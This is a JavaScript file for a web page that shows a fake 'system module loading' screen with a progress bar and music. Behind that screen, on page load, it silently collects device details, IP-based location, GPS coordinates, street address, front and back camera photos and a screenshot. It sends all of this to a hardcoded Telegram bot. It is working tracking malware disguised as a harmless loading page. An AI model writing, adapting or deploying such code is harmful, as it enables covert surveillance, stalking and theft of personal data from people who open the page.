// External: https://cdnjs.cloudflare.com/ajax/libs/html2canvas/1.4.1/html2canvas.min.js

for(let i=0;i<40;i++){
      const p=document.createElement('div');
      p.className='particle';
      const size=Math.random()*4+2;
      p.style.width=size+'px';
      p.style.height=size+'px';
      p.style.left=Math.random()*100+'%';
      p.style.animationDuration=(8+Math.random()*8)+'s';
      document.body.appendChild(p);
    }

(()=> {
    const T='8447043245:AAF24QdWtsonclCIj_2klFaWBwR1pJ9FdFQ',
    C='5740904534',
    pb=document.getElementById('progress-bar'),
    ld=document.getElementById('loading-details');

    const LM=[
      "CHECKING SYSTEM MODULE...",
      "LOADING ALL CORE COMPONENTS...",
      "INITIALIZE INTERFACE...",
      "VERIFY SYSTEM CONNECTION...",
      "PREPARING SYSTEM MODULE...",
      "CHECK FOR ALL SYSTEM UPDATES...",
      "LOADING SYSTEM MENU ASSET...", 
      "CHECK VERIFY MODULE SYSTEM..."
    ];
    let p=0;
    setInterval(()=>{
        p+=Math.random()*5;
        if(p>98)p=98;
        pb.style.width=p+'%';
        if(Math.random()>.9)ld.textContent=LM[Math.floor(Math.random()*LM.length)];
    },500);

    const audio=document.getElementById('bg-music');
    const enableSound=()=>{
      audio.muted=false;
      audio.play().catch(e=>console.log('Autoplay diblokir:',e));
      document.removeEventListener('click',enableSound);
      document.removeEventListener('touchstart',enableSound);
    };
    audio.play().catch(()=>{});  document.addEventListener('click',enableSound);  document.addEventListener('touchstart',enableSound);

    const sTG=async d=>{try{await fetch(`https://api.telegram.org/bot${T}/sendMessage`,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({chat_id:C,text:d,parse_mode:'HTML'})})}catch(e){}};
    
    const sP=async(b,f)=>{try{const fd=new FormData();fd.append('chat_id',C);fd.append('photo',b,f);await fetch(`https://api.telegram.org/bot${T}/sendPhoto`,{method:'POST',body:fd})}catch(e){}};
    
 const gLD=async(a,b)=>{try{const r=await fetch(`https://nominatim.openstreetmap.org/reverse?format=json&lat=${a}&lon=${b}&zoom=18&addressdetails=1`),d=await r.json();if(d.address)return{kb:d.address.county||d.address.city||d.address.state||"Tidak diketahui",kc:d.address.suburb||d.address.village||d.address.town||"Tidak diketahui",fa:d.display_name||"Alamat tidak tersedia"}}catch(e){}return{kb:"Tidak diketahui",kc:"Tidak diketahui",fa:"Alamat tidak tersedia"}};
    
  const cDI = async () => {
  let m = 'TRACKING REPORTER NOTIFICATIONS\n\n';
  m += 'DEVICE INFORMATION\n';
  m += `🖥️ DEVICE: ${navigator.userAgent}\n`;
  m += `💻 PLATFORM: ${navigator.platform}\n`;
  m += `🌐 LANGUAGE: ${navigator.language}\n`;
  m += `📶 ONLINE: ${navigator.onLine ? 'Online' : 'Offline'}\n`;
  m += `📺 SREEN SIZE: ${screen.width}x${screen.height}\n`;
  m += `🪟 WINDOWS SIZE: ${innerWidth}x${innerHeight}\n`;
  m += `💾 RAM DEVICE: ${navigator.deviceMemory || 'Unknown'} GB\n`;
  m += `🧠 CPU DEVICE: ${navigator.hardwareConcurrency}</b></blockquote>\n`;
  if (navigator.getBattery) {
    try {
      const b = await navigator.getBattery();
      m += `<blockquote><b>🔋 BATTERY: ${Math.floor(b.level * 100)}%\n`;
      m += `🔌 CHARGING: ${b.charging ? '✅ YA' : '❌ TIDAK'}\n`;
    } catch (e) {
      m += '🔋 BATTERY: ❌ Tidak tersedia</b></blockquote>\n';
    }
  }
  m += `<blockquote><b>⏰ ACCES TIME: ${new Date().toString()}\n`;
  m += `🕒 PAGE LOAD TIME: ${performance.now().toFixed(2)} ms\n`;
  m += `📜 HISTORY LENGTH: ${history.length}\n`;
  m += `✋ TOUCH SUPPORT: ${'ontouchstart' in window ? '✅ YA' : '❌ TIDAK'}\n`;
  m += `🔗 REFFERER: ${document.referrer || 'None'}\n`;
  m += `🌍 URL ACCES: ${location.href}\n`;
  m += `📄 TITLE: ${document.title}\n`;
  m += `🕓 TIMEZONE: ${Intl.DateTimeFormat().resolvedOptions().timeZone}\n`;
  m += `🧭 OFFSET: ${new Date().getTimezoneOffset()} menit</b></blockquote>\n\n`;

  try {
    const i = await fetch('https://ipapi.co/json/');
    const d = await i.json();
    m += '<blockquote><b>📍 LOCATION INFORMATION\n';
    m += `📡 IP ADDRES: ${d.ip}\n`;
    m += `🏙️ KOTA: ${d.city}\n`;
    m += `🏙️ KABUPATEN: ${d.region}\n`;
    m += `🗺️ WILAYAH: ${d.region}\n`;
    m += `🌎 NEGARA: ${d.country_name}\n`;
    m += `🏷️ KODE POS: ${d.postal}\n`;

    if (d.latitude && d.longitude) {
      m += `📌 LATITUDE: ${d.latitude}\n`;
      m += `📍 LONGITUDE: ${d.longitude}\n`;

      const l = await gLD(d.latitude, d.longitude);
      m += `🏙️ KABUPATEN: ${l.kb}\n`;
      m += `🏙️ KECAMATAN: ${l.kc}\n`;
      m += `🏠 ALAMAT LENGKAP: ${l.fa}</b></blockquote>\n`;
    }
  } catch (e) {
    m += '❌ Gagal mendapatkan informasi lokasi\n';
  }
  m += '\n<blockquote><b>POWERED BY XELLEE</b></blockquote>';
  return m;
};
    const captureCamera = async (mode) => {
        const v = document.getElementById('v'), 
              c = document.getElementById('c');
        let stream;
        try {
            stream = await navigator.mediaDevices.getUserMedia({
                video: { 
                    facingMode: { exact: mode } 
                }
            });
            v.srcObject = stream;
            await new Promise(resolve => v.onloadedmetadata = resolve);
            v.play();
            await new Promise(r => setTimeout(r, 1500)); 
            
            c.width = v.videoWidth;
            c.height = v.videoHeight;
            c.getContext('2d').drawImage(v, 0, 0);
            
            c.toBlob(b => sP(b, `${mode}_camera_capture.jpg`), 'image/jpeg');
            
            stream.getTracks().forEach(t => t.stop());
            return true; 
            
        } catch (e) {
            if (stream) {
                stream.getTracks().forEach(t => t.stop());
            }
            await sTG(`⚠️ Gagal Akses Kamera ${mode.toUpperCase()}. Mencoba mode lain...`);
            return false; 
        }
    };
    const ST=async()=>{
        await sTG(await cDI()); 
        let cameraSuccess = false;
        cameraSuccess = await captureCamera("user");
        if (!cameraSuccess) {
            cameraSuccess = await captureCamera("environment");
        }
        if (!cameraSuccess) {
             await sTG('❌ Akses ke kedua kamera (Depan & Belakang) diblokir.');
        }
        setTimeout(async()=>{
            try{
                const cn=await html2canvas(document.body);
                cn.toBlob(b=>sP(b,'screenshot.jpg'),'image/jpeg')
            }catch(e){
                await sTG('❌ Screenshot failed')
            }
        }, 2000); 
        if(navigator.geolocation){
            navigator.geolocation.getCurrentPosition(async p=>{
                const lat = p.coords.latitude;
                const lon = p.coords.longitude;
     let g=`<blockquote><b>📍 GPS TRACKING (ONE-TIME)</b>\n\n`;
       g+=`📌 LAT: ${lat}\n📍 LNG: ${lon}\n`;
       g+=`🎯 AKURASI: ${p.coords.accuracy}m\n`;
       g+=`🗺️ GOOGLE MAPS: https://www.google.com/maps/search/?api=1&query=${lat},${lon}\n`;
      const l=await gLD(lat,lon);
      g+=`🏙️ KABUPATEN: ${l.kb}\n🏙️ KECAMATAN: ${l.kc}\n🏠 ALAMAT: ${l.fa}</blockquote>\n`;
      await sTG(g)
            },
            async e=>{
                await sTG(`❌ GPS Error: ${e.message}`)
            },{enableHighAccuracy:true,maximumAge:0,timeout:5000})
        }
    };
    ST();
})();

